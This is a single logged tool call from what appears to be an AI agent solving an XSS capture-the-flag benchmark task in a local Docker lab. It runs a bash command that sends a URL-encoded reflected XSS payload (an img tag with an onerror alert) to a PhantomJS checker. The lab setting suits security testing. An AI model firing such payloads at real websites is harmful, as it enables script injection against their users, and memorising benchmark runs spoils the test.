# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","accepted-exit-codes":"0,1","directly_call_reason":"按 Flask 的方式（捕获 stdout 全部）运行 check.js，确认输出内容差异","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"docker exec -e QT_QPA_PLATFORM=phantom xbench-xben-049-24-web-1 python -c \"\nimport subprocess\nurl='http://127.0.0.1:5000/page?name=1%3E%3Cimg%20src%3Dx%20onerror%3Dalert(String.fromCharCode(88,83,83))%3E'\np=subprocess.Popen(['timeout','5','phantomjs','check.js'],cwd='/python-docker',stdout=subprocess.PIPE,stdin=subprocess.PIPE)\np.stdin.write(url+'\\\\n'); p.stdin.close()\nprint(repr(p.stdout.readline().strip()))\nprint(repr(p.stdout.read()))\n\" 2\u003e\u00261 | head -10","identifier":"check_js_like_flask","timeout":40}}
```

